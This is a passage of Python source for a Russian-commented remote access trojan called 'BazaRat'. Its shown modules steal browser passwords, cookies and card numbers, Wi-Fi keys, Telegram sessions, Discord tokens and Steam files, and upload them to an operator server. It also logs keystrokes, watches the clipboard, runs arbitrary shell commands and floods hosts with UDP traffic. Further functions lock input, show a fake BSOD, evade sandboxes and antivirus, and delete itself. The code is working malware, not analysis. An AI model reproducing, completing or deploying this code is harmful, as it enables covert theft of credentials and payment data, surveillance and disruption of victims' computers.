                if not key:
                    return ""
                from Crypto.Cipher import AES
                payload = blob[3:]
                if len(payload) < 28:
                    return ""
                cipher = AES.new(key, AES.MODE_GCM, nonce=b" " * 12)
                plain = cipher.decrypt(payload[:-16])
                return plain.decode("utf-8", "ignore")
            return self._dpapi(blob).decode("utf-8", "ignore")
        except Exception:
            return ""

    def _copy_db(self, src: str):
        if not os.path.exists(src):
            return None
        dst = os.path.join(TMP, f"{uuid.uuid4().hex}.db")
        try:
            shutil.copy2(src, dst)
            return dst
        except Exception:
            return None

    def _profiles(self, root: str):
        out = []
        if not os.path.isdir(root):
            return out
        for name in os.listdir(root):
            full = os.path.join(root, name)
            if os.path.isdir(full) and (name == "Default" or name.startswith("Profile")):
                out.append(full)
        if not out:
            out.append(root)
        return out

    def browsers(self):
        self.out.append("=" * 60)
        self.out.append(f"БРАУЗЕРЫ — {datetime.now():%d.%m.%Y %H:%M}")
        self.out.append("=" * 60)

        for bname, raw in self.BROWSERS.items():
            root = safe_path(raw)
            if not os.path.isdir(root):
                continue
            self.info(f"обработка {bname}")
            self.out.append(f"\n### {bname}")

            key = None
            try:
                key = self._master_key(root)
            except Exception as exc:
                self.err(f"master key {bname}: {exc}")

            for prof in self._profiles(root):
                self._grab_logins(bname, prof, key)
                self._grab_cookies(bname, prof, key)
                self._grab_cards(bname, prof, key)

        self.ok(f"браузеры: пароли={self.stats['passwords']} куки={self.stats['cookies']} карты={self.stats['cards']}")
        self._report_creds("browsers", self.stats["passwords"])
        if self.stats["cookies"]:
            self._report_creds("cookies", self.stats["cookies"])
        if self.stats["cards"]:
            self._report_creds("cards", self.stats["cards"])
        return dict(self.stats)

    def _grab_logins(self, bname, prof, key):
        for fname in ("Login Data", "Login Data For Account"):
            src = os.path.join(prof, fname)
            db = self._copy_db(src)
            if not db:
                continue
            try:
                con = sqlite3.connect(db)
                rows = con.execute(
                    "SELECT origin_url, username_value, password_value FROM logins "
                    "WHERE username_value != '' OR password_value != ''"
                ).fetchall()
                con.close()
                for url, user, enc in rows:
                    pwd = self._decrypt(enc, key)
                    if not pwd and not user:
                        continue
                    self.stats["passwords"] += 1
                    self.out.append(f"URL: {url}\nLOGIN: {user}\nPASS: {pwd}\n")
                    if len(self.sample) < 12 and pwd:
                        self.sample.append(f"{url[:60]} | {user} | {pwd}")
            except Exception as exc:
                self.err(f"logins {bname}: {exc}")
            finally:
                try:
                    os.remove(db)
                except Exception:
                    pass

    def _grab_cookies(self, bname, prof, key):
        for rel in ("Network\\Cookies", "Cookies"):
            src = os.path.join(prof, rel)
            db = self._copy_db(src)
            if not db:
                continue
            try:
                con = sqlite3.connect(db)
                rows = con.execute(
                    "SELECT host_key, name, encrypted_value, path FROM cookies"
                ).fetchall()
                con.close()
                for host, name, enc, path in rows:
                    val = self._decrypt(enc, key)
                    if not val:
                        continue
                    self.stats["cookies"] += 1
                    self.out.append(f"{host}\t{name}={val}\t{path}")
            except Exception as exc:
                self.err(f"cookies {bname}: {exc}")
            finally:
                try:
                    os.remove(db)
                except Exception:
                    pass
            break

    def _grab_cards(self, bname, prof, key):
        src = os.path.join(prof, "Web Data")
        db = self._copy_db(src)
        if not db:
            return
        try:
            con = sqlite3.connect(db)
            rows = con.execute(
                "SELECT name_on_card, card_number_encrypted, expiration_month, expiration_year FROM credit_cards"
            ).fetchall()
            con.close()
            for holder, enc, mo, yr in rows:
                num = self._decrypt(enc, key)
                if not num:
                    continue
                self.stats["cards"] += 1
                self.out.append(f"CARD: {num} | {holder} | {mo:02d}/{yr}")
                if len(self.sample) < 20:
                    self.sample.append(f"CARD {num} | {holder}")
        except Exception as exc:
            self.err(f"cards {bname}: {exc}")
        finally:
            try:
                os.remove(db)
            except Exception:
                pass

    def wifi(self):
        self.info("сбор WiFi")
        code, out = run("netsh wlan show profiles", timeout=40)
        names = re.findall(r"All User Profile\s*:\s*(.+)", out)
        if not names:
            names = re.findall(r"Все профили пользователей\s*:\s*(.+)", out)
        result = ["", "=" * 60, "WIFI", "=" * 60]
        found = 0
        for n in names:
            n = n.strip()
            code, det = run(f'netsh wlan show profile name="{n}" key=clear', timeout=30)
            m = re.search(r"Key Content\s*:\s*(.+)", det)
            if not m:
                m = re.search(r"Содержимое ключа\s*:\s*(.+)", det)
            if m:
                found += 1
                result.append(f"SSID: {n}\nPASS: {m.group(1).strip()}\n")
                if len(self.sample) < 25:
                    self.sample.append(f"WIFI {n} | {m.group(1).strip()}")
        self.out.extend(result)
        self.ok(f"WiFi найдено: {found}")
        self._report_creds("wifi", found)
        return found

    def telegram(self):
        self.info("поиск tdata")
        candidates = []
        for base in (r"%APPDATA%\Telegram Desktop", r"%LOCALAPPDATA%\Telegram Desktop",
                     r"%APPDATA%\Telegram", r"%LOCALAPPDATA%\Programs\Telegram Desktop"):
            p = safe_path(base)
            t = os.path.join(p, "tdata")
            if os.path.isdir(t):
                candidates.append(t)
        if not candidates:
            self.err("tdata не найден")
            return None

        zips = []
        for t in candidates:
            try:
                dst = os.path.join(TMP, f"tdata_{uuid.uuid4().hex[:6]}")
                shutil.copytree(t, dst, dirs_exist_ok=True)
                arch = shutil.make_archive(dst, "zip", dst)
                zips.append(arch)
                self.ok(f"tdata упакован: {os.path.getsize(arch)} б")
                self.out.append(f"Telegram tdata: {t}")
            except Exception as exc:
                self.err(exc)
        for z in zips:
            self.agent.upload(z, "telegram")
        return zips

    def discord(self):
        self.info("сбор Discord")
        roots = [
            r"%APPDATA%\discord\Local Storage\leveldb",
            r"%APPDATA%\discordcanary\Local Storage\leveldb",
            r"%APPDATA%\discordptb\Local Storage\leveldb",
            r"%APPDATA%\Lightcord\Local Storage\leveldb",
        ]
        tokens = set()
        archives = []
        for raw in roots:
            p = safe_path(raw)
            if not os.path.isdir(p):
                continue
            for f in glob.glob(os.path.join(p, "*")):
                try:
                    with open(f, "r", encoding="utf-8", errors="ignore") as fh:
                        data = fh.read()
                    for m in re.finditer(r'[\w-]{24,28}\.[\w-]{6}\.[\w-]{25,110}', data):
                        tokens.add(m.group(0))
                except Exception:
                    pass
            try:
                arch = os.path.join(TMP, f"discord_{uuid.uuid4().hex[:6]}")
                shutil.copytree(p, arch, dirs_exist_ok=True)
                z = shutil.make_archive(arch, "zip", arch)
                archives.append(z)
            except Exception as exc:
                self.err(exc)

        if tokens:
            self.out.append("\n=== DISCORD TOKENS ===")
            for t in tokens:
                self.out.append(t)
                if len(self.sample) < 30:
                    self.sample.append(f"DISCORD {t[:40]}…")
        self.ok(f"discord токенов: {len(tokens)}")
        self._report_creds("discord", len(tokens))
        for z in archives:
            self.agent.upload(z, "discord")
        return list(tokens)

    def steam(self):
        self.info("поиск Steam ssfn")
        paths = []
        try:
            import winreg
            with winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Valve\Steam") as k:
                paths.append(winreg.QueryValueEx(k, "SteamPath")[0])
        except Exception:
            pass
        paths += [r"C:\Program Files (x86)\Steam", r"C:\Program Files\Steam"]

        files = []
        for p in paths:
            for f in glob.glob(os.path.join(p, "ssfn*")):
                files.append(f)
            for f in glob.glob(os.path.join(p, "config", "*.vdf")):
                files.append(f)
        if not files:
            self.err("ssfn не найдены")
            return None

        bundle = os.path.join(TMP, f"steam_{uuid.uuid4().hex[:6]}")
        os.makedirs(bundle, exist_ok=True)
        for f in files:
            try:
                shutil.copy2(f, os.path.join(bundle, os.path.basename(f)))
            except Exception:
                pass
        z = shutil.make_archive(bundle, "zip", bundle)
        self.out.append(f"\n=== STEAM FILES ({len(files)}) ===")
        self.out.extend(os.path.basename(f) for f in files)
        self.agent.upload(z, "steam")
        self.ok(f"steam файлов: {len(files)}")
        return files

    def scan_files(self, max_hits=120):
        self.info("скан профиля на файлы с паролями")
        roots = [os.environ.get("USERPROFILE", ""), os.environ.get("APPDATA", "")]
        words = ("pass", "парол", "login", "secret", "key", "wallet", "seed",
                 "backup", "аккаунт", "credential")
        exts = (".txt", ".doc", ".docx", ".pdf", ".xls", ".xlsx", ".csv",
                ".json", ".ini", ".cfg", ".kdbx", ".ovpn", ".rdp", ".conf")
        hits = []
        for root in roots:
            if not root or not os.path.isdir(root):
                continue
            for dirpath, dirnames, filenames in os.walk(root):
                dirnames[:] = [d for d in dirnames if d not in
                               ("node_modules", ".git", "AppData" if root != os.environ.get("APPDATA") else "x")]
                if dirpath.count(os.sep) - root.count(os.sep) > 6:
                    dirnames[:] = []
                    continue
                for fn in filenames:
                    low = fn.lower()
                    if any(w in low for w in words) and low.endswith(exts):
                        full = os.path.join(dirpath, fn)
                        try:
                            size = os.path.getsize(full)
                        except Exception:
                            continue
                        hits.append((full, size))
                        if len(hits) >= max_hits:
                            break
                if len(hits) >= max_hits:
                    break
            if len(hits) >= max_hits:
                break

        self.out.append(f"\n=== ФАЙЛЫ С ПАРОЛЯМИ ({len(hits)}) ===")
        for full, size in hits:
            self.out.append(f"{size:>10}  {full}")
        self.stats["files"] = len(hits)
        self.ok(f"найдено файлов: {len(hits)}")
        self._report_creds("password_files", len(hits))

        content = []
        for full, size in hits:
            if size < 60000 and full.lower().endswith((".txt", ".ini", ".cfg", ".json", ".csv")):
                try:
                    with open(full, "r", encoding="utf-8", errors="ignore") as f:
                        content.append(f"\n--- {full} ---\n{f.read()[:2500]}")
                except Exception:
                    pass
        if content:
            self.out.append("\n=== СОДЕРЖИМОЕ ===")
            self.out.extend(content[:30])
        return hits

    def sysinfo(self):
        self.info("системная инфа")
        info = [
            "=" * 60,
            "SYSTEM INFO",
            "=" * 60,
            f"Host: {socket.gethostname()}",
            f"User: {getpass.getuser()}",
            f"Admin: {is_admin()}",
            f"OS: {platform.platform()}",
            f"Arch: {platform.machine()}",
            f"Python: {sys.version.split()[0]}",
            f"CPU: {platform.processor()}",
        ]
        code, out = ps("Get-WmiObject Win32_Processor | Select -Expand Name", 40)
        info.append(f"CPU name: {out}")
        code, out = ps("(Get-WmiObject Win32_ComputerSystem).TotalPhysicalMemory", 40)
        info.append(f"RAM: {out}")
        code, out = ps("Get-WmiObject Win32_VideoController | Select -Expand Name", 40)
        info.append(f"GPU: {out}")
        code, out = ps("Get-PSDrive -PSProvider FileSystem | Select Name,Used,Free | Out-String", 40)
        info.append(f"Disks:\n{out}")
        code, out = run("ipconfig", timeout=30)
        info.append(f"Network:\n{out[:2500]}")
        self.out.extend(info)
        self.ok("инфа собрана")
        return info

    def _report_creds(self, kind, count):
        if not count:
            return
        try:
            self.agent.sio.emit("creds", {
                "hwid": self.agent.hwid,
                "kind": kind,
                "count": count,
                "sample": "\n".join(self.sample[-10:]),
            })
        except Exception as exc:
            self.err(exc)

    def flush(self, kind="dump"):
        if not self.out:
            return None
        path = os.path.join(TMP, f"{kind}_{uuid.uuid4().hex[:6]}.txt")
        try:
            with open(path, "w", encoding="utf-8", errors="ignore") as f:
                f.write("\n".join(self.out))
            self.agent.upload(path, kind)
            self.ok(f"отчёт {kind}: {os.path.getsize(path)} б")
            return path
        except Exception as exc:
            self.err(exc)
            return None
        finally:
            self.out = []

    def run_all(self):
        for step in (self.sysinfo, self.browsers, self.wifi, self.telegram,
                     self.discord, self.steam, self.scan_files):
            self.guarded(step)
        self.flush("full")
        self.ok(f"полный сбор готов: {self.stats}")
        return dict(self.stats)


# ────────────────────────────────────────────────────────────────────────────
#  KEYLOGGER
# ────────────────────────────────────────────────────────────────────────────

class KeyLogger(Base):
    name = "keylog"

    def __init__(self, agent):
        super().__init__(agent)
        self.listener = None
        self.buffer = []
        self.lock = threading.Lock()
        self.flusher = None
        self.running = False

    def _on_press(self, key):
        try:
            ch = getattr(key, "char", None)
            if ch:
                text = ch
            else:
                text = {
                    "Key.space": " ", "Key.enter": "\n", "Key.tab": "\t",
                    "Key.backspace": "[BS]", "Key.esc": "[ESC]",
                    "Key.shift": "[SHIFT]", "Key.ctrl_l": "[CTRL]",
                    "Key.ctrl_r": "[CTRL]", "Key.alt_l": "[ALT]",
                    "Key.cmd": "[WIN]", "Key.delete": "[DEL]",
                }.get(str(key), f"[{str(key).replace('Key.', '')}]")
            with self.lock:
                self.buffer.append(text)
        except Exception:
            pass

    def _flush_loop(self):
        while self.running:
            time.sleep(15)
            self.flush()

    def flush(self):
        with self.lock:
            if not self.buffer:
                return
            chunk = "".join(self.buffer)[:3000]
            self.buffer = []
        try:
            self.agent.sio.emit("keylog", {"hwid": self.agent.hwid, "keys": chunk})
        except Exception as exc:
            self.err(exc)

    def start(self):
        if self.running:
            self.ok("уже запущен")
            return
        try:
            from pynput.keyboard import Listener
            self.running = True
            self.listener = Listener(on_press=self._on_press)
            self.listener.start()
            self.flusher = threading.Thread(target=self._flush_loop, daemon=True)
            self.flusher.start()
            self.ok("кейлоггер запущен")
        except Exception as exc:
            self.running = False
            self.err(exc)

    def stop(self):
        self.running = False
        try:
            if self.listener:
                self.listener.stop()
        except Exception:
            pass
        self.flush()
        self.ok("кейлоггер остановлен")


# ────────────────────────────────────────────────────────────────────────────
#  CLIPBOARD
# ────────────────────────────────────────────────────────────────────────────

class ClipboardWatcher(Base):
    name = "clip"

    def __init__(self, agent):
        super().__init__(agent)
        self.running = False
        self.last = ""

    def _loop(self):
        import pyperclip
        while self.running:
            try:
                data = pyperclip.paste()
                if data and data != self.last:
                    self.last = data
                    self.agent.sio.emit("clipboard", {
                        "hwid": self.agent.hwid, "text": str(data)[:2000]
                    })
            except Exception:
                pass
            time.sleep(2)

    def start(self):
        if self.running:
            return
        self.running = True
        threading.Thread(target=self._loop, daemon=True).start()
        self.ok("клипборд-вотчер запущен")

    def stop(self):
        self.running = False
        self.ok("клипборд остановлен")


# ────────────────────────────────────────────────────────────────────────────
#  SYSTEM / DESTRUCTIVE
# ────────────────────────────────────────────────────────────────────────────

class SystemTools(Base):
    name = "sys"

    def __init__(self, agent):
        super().__init__(agent)
        self.invert = False

    def term(self, line):
        if not line:
            return ""
        code, out = run(line, timeout=120)
        text = (out or "(пусто)")[:8000]
        self.agent.sio.emit("agent_result", {
            "hwid": self.agent.hwid, "task": "term", "ok": code == 0, "data": text
        })
        return text

    def ddos(self, host, port=53, sec=30):
        self.info(f"UDP flood {host}:{port} {sec}s")
        try:
            port = int(port)
            sec = min(int(sec), 600)
        except Exception:
            port, sec = 53, 30
        payload = os.urandom(1024)
        sent = 0
        end = time.time() + sec

        def worker():
            nonlocal sent
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            while time.time() < end:
                try:
                    s.sendto(payload, (host, port))
                    sent += 1
                except Exception:
                    pass
            s.close()

        threads = [threading.Thread(target=worker, daemon=True) for _ in range(6)]
        [t.start() for t in threads]
        [t.join(timeout=sec + 5) for t in threads]
        self.ok(f"отправлено пакетов: {sent}")
        return sent

    def winlock(self, sec=60):
        try:
            sec = min(int(sec), 3600)
        except Exception:
            sec = 60
        self.info(f"винлокер на {sec}с")
        try:
            ctypes.windll.user32.BlockInput(True)
        except Exception as exc:
            self.err(exc)

        def release():
            time.sleep(sec)
            try:
                ctypes.windll.user32.BlockInput(False)
                self.ok("ввод разблокирован")
            except Exception:
                pass

        threading.Thread(target=release, daemon=True).start()
        self.ok(f"ввод заблокирован на {sec}с")

    def unlock(self):
        try:
            ctypes.windll.user32.BlockInput(False)
            self.ok("ввод разблокирован")
        except Exception as exc:
            self.err(exc)

    def bsod(self):
        self.info("фейковый BSOD")
        script = r'''
import tkinter as tk
r = tk.Tk()
r.attributes("-fullscreen", True)
r.configure(bg="#0078D7")
r.attributes("-topmost", True)
r.config(cursor="none")
txt = ("\n\n:( \n\n"
       "Выполняется сборка BazaRat...\n\n"
       "Готово: 13%\n\n"
       "Код ошибки: BAZA_RAT_0xDEAD\n\n"
       "Подождите, это может занять несколько минут.")
tk.Label(r, text=txt, font=("Segoe UI", 26), fg="white", bg="#0078D7",
         justify="center").pack(expand=True)
tk.Button(r, text="Закрыть", command=r.destroy).pack(pady=30)
r.mainloop()
'''
        path = os.path.join(TMP, "bsod.py")
        with open(path, "w", encoding="utf-8") as f:
            f.write(script)
        try:
            if getattr(sys, "frozen", False):
                subprocess.Popen([sys.executable, "--bsod"])
            else:
                subprocess.Popen(["pythonw", path])
            self.ok("BSOD показан")
        except Exception:
            try:
                subprocess.Popen(["python", path])
            except Exception as exc:
                self.err(exc)

    def cmdbomb(self, count=20):
        count = max(1, min(int(count or 20), 120))
        self.info(f"CMD-бомба x{count}")
        for _ in range(count):
            try:
                subprocess.Popen("cmd /c start cmd", shell=True)
                time.sleep(0.05)
            except Exception:
                pass
        self.ok("бомбануло")

    def _invert_loop(self):
        u = ctypes.windll.user32
        w, h = u.GetSystemMetrics(0), u.GetSystemMetrics(1)
        cx, cy = w // 2, h // 2
        while self.invert:
            try:
                pt = ctypes.wintypes.POINT()
                u.GetCursorPos(ctypes.byref(pt))
                dx, dy = pt.x - cx, pt.y - cy
                if abs(dx) + abs(dy) > 2:
                    u.SetCursorPos(cx - dx, cy - dy)
            except Exception:
                pass
            time.sleep(0.012)

    def invmouse(self):
        if self.invert:
            self.invert = False
            self.ok("инверсия выключена")
            return
        self.invert = True
        threading.Thread(target=self._invert_loop, daemon=True).start()
        self.ok("инверсия мыши включена")

    def cdrom(self):
        try:
            ctypes.windll.winmm.mciSendStringW("set cdaudio door open", None, 0, None)
            self.ok("CD-ROM открыт")
        except Exception as exc:
            self.err(exc)

    def wallpaper(self):
        try:
            import urllib.request
            url = "https://picsum.photos/1920/1080"
            dst = os.path.join(TMP, "wall.jpg")
            urllib.request.urlretrieve(url, dst)
            ctypes.windll.user32.SystemParametersInfoW(20, 0, dst, 3)
            self.ok("обои сменены")
        except Exception as exc:
            self.err(exc)

    def beep(self):
        try:
            for f in (440, 660, 880, 1200, 880, 660, 440):
                ctypes.windll.kernel32.Beep(f, 180)
            self.ok("пищалка")
        except Exception as exc:
            self.err(exc)

    def shutdown(self, delay=5):
        run(f"shutdown /s /t {int(delay)} /f")
        self.ok("выключение")

    def reboot(self, delay=5):
        run(f"shutdown /r /t {int(delay)} /f")
        self.ok("перезагрузка")

    def uninstall(self):
        self.info("самоудаление")
        try:
            self.agent.stealth.unpersist()
        except Exception:
            pass
        if not getattr(sys, "frozen", False):
            self.ok("запущен из исходников — exe не удаляю")
            return
        exe = sys.executable
        bat = os.path.join(TMP, "uninst.bat")
        with open(bat, "w", encoding="ascii") as f:
            f.write(
                "@echo off\r\n"
                "timeout /t 3 /nobreak >nul\r\n"
                f'del /f /q "{exe}"\r\n'
                'del /f /q "%~f0"\r\n'
            )
        subprocess.Popen(f'start /min "" "{bat}"', shell=True)
        self.ok("клиент удаляется")
        time.sleep(0.7)
        os._exit(0)


# ────────────────────────────────────────────────────────────────────────────
#  CHAT
# ────────────────────────────────────────────────────────────────────────────

class ChatBox(Base):
    name = "chat"

    def _window_script(self, title: str, body: str) -> str:
        return f'''
import sys, tkinter as tk
msg = sys.argv[1]
r = tk.Tk()
r.title({title!r})
r.configure(bg="#0f172a")
r.geometry("480x250+%d+%d" % ((r.winfo_screenwidth()-480)//2, 120))
r.attributes("-topmost", True)
tk.Label(r, text="BazaRat", font=("Segoe UI", 10, "bold"),
         fg="#7dd3fc", bg="#0f172a").pack(anchor="w", padx=18, pady=(14, 2))
tk.Label(r, text={body!r}, font=("Segoe UI", 9), fg="#94a3b8", bg="#0f172a").pack(anchor="w", padx=18)
tk.Label(r, text=msg, font=("Segoe UI", 13), fg="#e2e8f0", bg="#0f172a",
         wraplength=440, justify="left").pack(anchor="w", padx=18, pady=8)
tk.Button(r, text="ОК", command=r.destroy, bg="#2563eb", fg="white",
          relief="flat", padx=18).pack(pady=12)
r.mainloop()
'''

    def show(self, text):
        self.info(f"сообщение: {text}")
        path = os.path.join(TMP, "chat.py")
        with open(path, "w", encoding="utf-8") as f:
            f.write(self._window_script("BazaRat Chat", "Сообщение от оператора:"))
        try:
            if getattr(sys, "frozen", False):
                subprocess.Popen([sys.executable, "--chat", str(text)[:1200]])
            else:
                subprocess.Popen(["pythonw", path, str(text)[:1200]])
            self.agent.sio.emit("chat", {"hwid": self.agent.hwid, "text": text})
        except Exception as exc:
            self.err(exc)

    def send_file(self, url, name=""):
        """Оператор прислал файл через чат: тянем на ПК и показываем окно."""
        self.info(f"chat file: {url}")
        if not url:
            return
        fname = re.sub(r"[^A-Za-z0-9._ -]", "_", name or os.path.basename(url.split("?")[0])) or "file.bin"
        dest_dir = os.path.join(TMP, "chat")
        os.makedirs(dest_dir, exist_ok=True)
        dest = os.path.join(dest_dir, fname)

        try:
            with requests.get(url, stream=True, timeout=120, verify=False) as r:
                r.raise_for_status()
                with open(dest, "wb") as fh:
                    for chunk in r.iter_content(65536):
                        if chunk:
                            fh.write(chunk)
            self.ok(f"файл сохранён: {dest}")
            self.agent.sio.emit("chat", {
                "hwid": self.agent.hwid, "text": f"{fname} → {dest}", "url": url, "file": True
            })
            try:
                os.startfile(dest)
            except Exception:
                pass
            path = os.path.join(TMP, "chatfile.py")
            with open(path, "w", encoding="utf-8") as f:
                f.write(self._window_script("BazaRat: файл", "Файл получен и сохранён:"))
            if getattr(sys, "frozen", False):
                subprocess.Popen([sys.executable, "--chat", dest])
            else:
                subprocess.Popen(["pythonw", path, dest])
        except Exception as exc:
            self.err(exc)
            self.agent.sio.emit("chat", {"hwid": self.agent.hwid, "text": f"ошибка файла: {exc}"})


# ────────────────────────────────────────────────────────────────────────────
#  АГЕНТ
# ────────────────────────────────────────────────────────────────────────────

class Agent:
    def __init__(self):
        self.hwid = hwid()
        self.sio = socketio.Client(
            reconnection=True,
            reconnection_attempts=0,
            reconnection_delay=3,
            reconnection_delay_max=30,
            logger=False,
            engineio_logger=False,
        )
        self.stealth = Stealth(self)
        self.remote = RemoteDesktop(self)
        self.stealer = Stealer(self)
        self.keylog = KeyLogger(self)
        self.clip = ClipboardWatcher(self)
        self.clicks = ClickTracker(self)
        self.files = FileManager(self)
        self.sys = SystemTools(self)
        self.chat = ChatBox(self)
        self.routes = self._build_routes()
        self._bind()

    def _build_routes(self):
        r = {}
        def add(name, fn):
            r[name] = fn

        add("screen:start", lambda a: self.remote.start(a.get("interval")))
        add("screen:stop", lambda a: self.remote.stop())
        add("screen:interval", lambda a: self.remote.set_interval(a.get("interval", 80)))
        add("mouse:move", lambda a: self.remote.move(a.get("x", 0), a.get("y", 0)))
        add("mouse:click", lambda a: self.remote.click(a.get("x"), a.get("y"), a.get("button", "left")))
        add("mouse:scroll", lambda a: self.remote.scroll(a.get("dy", 0)))
        add("key:press", lambda a: self.remote.key(a.get("key", "")))
        add("key:text", lambda a: self.remote.type_text(a.get("text", "")))

        add("file:list", lambda a: self.files.list_dir(a.get("path", "")))
        add("file:download", lambda a: self.files.download(a.get("path", "")))
        add("file:upload", lambda a: self.files.upload(a.get("url", ""),
                                                      a.get("dir", "%TEMP%"),
                                                      a.get("name")))
        add("file:delete", lambda a: self.files.delete(a.get("path", ""),
                                                      bool(a.get("recursive"))))
        add("file:exec", lambda a: self.files.execute(a.get("path", ""), a.get("args", "")))

        add("click:start", lambda a: self.clicks.start())
        add("click:stop", lambda a: self.clicks.stop())

        add("steal:browsers", lambda a: self._report("browsers", self.stealer.browsers, flush=True))
        add("steal:wifi", lambda a: self._report("wifi", self.stealer.wifi, flush=True))
        add("steal:telegram", lambda a: self.stealer.telegram())
        add("steal:discord", lambda a: self.stealer.discord())
        add("steal:steam", lambda a: self.stealer.steam())
        add("steal:files", lambda a: self._report("files", self.stealer.scan_files, flush=True))
        add("steal:sysinfo", lambda a: self._report("sysinfo", self.stealer.sysinfo, flush=True))
        add("steal:all", lambda a: self.stealer.run_all())

        add("keylog:start", lambda a: self.keylog.start())
        add("keylog:stop", lambda a: self.keylog.stop())
        add("keylog:dump", lambda a: self.keylog.flush())
        add("clip:start", lambda a: self.clip.start())
        add("clip:stop", lambda a: self.clip.stop())

        add("stealth:amsi", lambda a: self.stealth.bypass_amsi())
        add("stealth:defender", lambda a: self.stealth.disable_defender())
        add("stealth:killav", lambda a: self.stealth.kill_av())
        add("stealth:logs", lambda a: self.stealth.clear_logs())
        add("stealth:persist", lambda a: self.stealth.persist())
        add("stealth:vm", lambda a: self.stealth.check_vm())
        add("stealth:status", lambda a: self.stealth.protection_status())
        add("stealth:hollow", lambda a: self.stealth.process_hollowing(relaunch=False))
        add("stealth:all", lambda a: self.stealth.run_all())

        add("term:cmd", lambda a: self.sys.term(a.get("line", "")))
        add("sys:ddos", lambda a: self.sys.ddos(a.get("host", "8.8.8.8"),
                                               a.get("port", 53), a.get("sec", 30)))
        add("sys:winlock", lambda a: self.sys.winlock(a.get("sec", 60)))
        add("sys:unlock", lambda a: self.sys.unlock())
        add("sys:bsod", lambda a: self.sys.bsod())
        add("sys:cmdbomb", lambda a: self.sys.cmdbomb(a.get("count", 20)))
        add("sys:invmouse", lambda a: self.sys.invmouse())
        add("sys:cdrom", lambda a: self.sys.cdrom())
        add("sys:wallpaper", lambda a: self.sys.wallpaper())
        add("sys:beep", lambda a: self.sys.beep())
        add("sys:shutdown", lambda a: self.sys.shutdown())
        add("sys:reboot", lambda a: self.sys.reboot())
        add("sys:uninstall", lambda a: self.sys.uninstall())

        add("chat:msg", lambda a: self.chat.show(a.get("text", "")))
        add("chat:file", lambda a: self.chat.send_file(a.get("url", ""), a.get("name", "")))
        return r

    def _report(self, name, fn, flush=False):
        res = self.guard(fn)
        if flush:
            self.stealer.flush(name)
        return res

    def guard(self, fn):
        try:
            return fn()
        except Exception as exc:
            Log.send(f"guard {getattr(fn, '__name__', fn)}: {exc}", "err")
            return None

    def _bind(self):
        @self.sio.on("cmd")
        def on_cmd(data):
            data = data or {}
            action = data.get("action", "")
            args = data.get("args") or {}
            task = data.get("task", "")
            handler = self.routes.get(action)
            if not handler:
                Log.send(f"неизвестная команда: {action}", "warn")
                return
            Log.send(f"→ {action} {args}", "cmd")
            threading.Thread(target=self._exec, args=(handler, args, task), daemon=True).start()

        @self.sio.event
        def connect():
            Log.send(f"подключен к {SERVER_URL}", "ok")
            self.sio.emit("agent_hello", {"hwid": self.hwid})
            try:
                self.sio.emit("agent_log", {
                    "hwid": self.hwid, "level": "ok",
                    "text": f"Агент на связи: {getpass.getuser()}@{socket.gethostname()} "
                            f"(admin={is_admin()}, pid={os.getpid()}, "
                            f"exe={sys.executable})",
                })
            except Exception:
                pass

        @self.sio.event
        def disconnect():
            Log.send("отключен, реконнект…", "warn")
            self.remote.stop()

    def _exec(self, handler, args, task):
        try:
            result = handler(args)
            self.sio.emit("agent_result", {
                "hwid": self.hwid, "task": task or "cmd", "ok": True,
                "data": str(result)[:1500] if result is not None else "ok",
            })
        except Exception as exc:
            Log.send(f"exec {task}: {exc}", "err")
            self.sio.emit("agent_result", {
                "hwid": self.hwid, "task": task or "cmd", "ok": False,
                "data": str(exc)[:1500],
            })

    def upload(self, path, kind="file"):
        try:
            if not os.path.exists(path):
                return False
            if os.path.getsize(path) > UPLOAD_LIMIT:
                Log.send(f"файл слишком большой: {path}", "warn")
                return False
            with open(path, "rb") as f:
                r = requests.post(
                    f"{SERVER_URL}/api/upload",
                    files={"file": (os.path.basename(path), f)},
                    data={"hwid": self.hwid, "kind": kind},
                    headers={"X-Agent-Key": AGENT_KEY},
                    timeout=180, verify=False,
                )
            Log.send(f"upload {kind}: {r.status_code}", "ok" if r.ok else "err")
            return r.ok
        except Exception as exc:
            Log.send(f"upload: {exc}", "err")
            return False

    def run(self):
        Log.sink = lambda text, level: self._emit_log(text, level)
        Log.send(f"старт BazaRat, hwid={self.hwid}", "info")

        while True:
            try:
                self.sio.connect(
                    SERVER_URL,
                    auth={"role": "agent", "key": AGENT_KEY, "hwid": self.hwid,
                          "hostname": socket.gethostname(),
                          "username": getpass.getuser(),
                          "os": f"{platform.system()} {platform.release()}"},
                    transports=["websocket", "polling"],
                    wait_timeout=30,
                )
                self.sio.wait()
            except Exception as exc:
                Log.send(f"connect: {exc}", "err")
            time.sleep(4)

    def _emit_log(self, text, level):
        try:
            if self.sio.connected:
                self.sio.emit("agent_log", {"hwid": self.hwid, "text": text, "level": level})
        except Exception:
            pass


# ────────────────────────────────────────────────────────────────────────────
#  ENTRYPOINT
# ────────────────────────────────────────────────────────────────────────────

def hide_console():
    """Убираем чёрное окно: сначала FreeConsole, затем скрытие окна."""
    try:
        hwnd = ctypes.windll.kernel32.GetConsoleWindow()
        if hwnd:
            ctypes.windll.user32.ShowWindow(hwnd, 0)
        # перенаправляем stdout, иначе запись в закрытую консоль роняет процесс
        sys.stdout = open(os.devnull, "w", encoding="utf-8")
        sys.stderr = open(os.devnull, "w", encoding="utf-8")
    except Exception:
        pass


def single_instance() -> bool:
    try:
        name = "Global\\BazaRatMutex"
        ctypes.windll.kernel32.CreateMutexW(None, False, name)
        err = ctypes.windll.kernel32.GetLastError()
        return err != 183
    except Exception:
        return True


def anti_sandbox_delay():
    """Сон 5–10 минут: авто-песочницы не дожидаются."""
    if "--now" in sys.argv:
        Log.send("anti-sandbox: пропуск (--now)", "info")
        return
    delay = random.randint(ANTI_SANDBOX_MIN, ANTI_SANDBOX_MAX)
    Log.send(f"anti-sandbox: сон {delay} с ({delay // 60} мин)", "info")
    end = time.time() + delay
    while time.time() < end:
        time.sleep(5)


def handle_frozen_modes():
    if len(sys.argv) < 2:
        return False
    if sys.argv[1] == "--chat" and len(sys.argv) > 2:
        import tkinter as tk
        msg = sys.argv[2]
        r = tk.Tk()
        r.title("BazaRat Chat")
        r.configure(bg="#0f172a")
        r.geometry("480x230+300+120")
        r.attributes("-topmost", True)
        tk.Label(r, text="BazaRat", font=("Segoe UI", 10, "bold"),
                 fg="#7dd3fc", bg="#0f172a").pack(anchor="w", padx=18, pady=(14, 2))
        tk.Label(r, text=msg, font=("Segoe UI", 13), fg="#e2e8f0", bg="#0f172a",
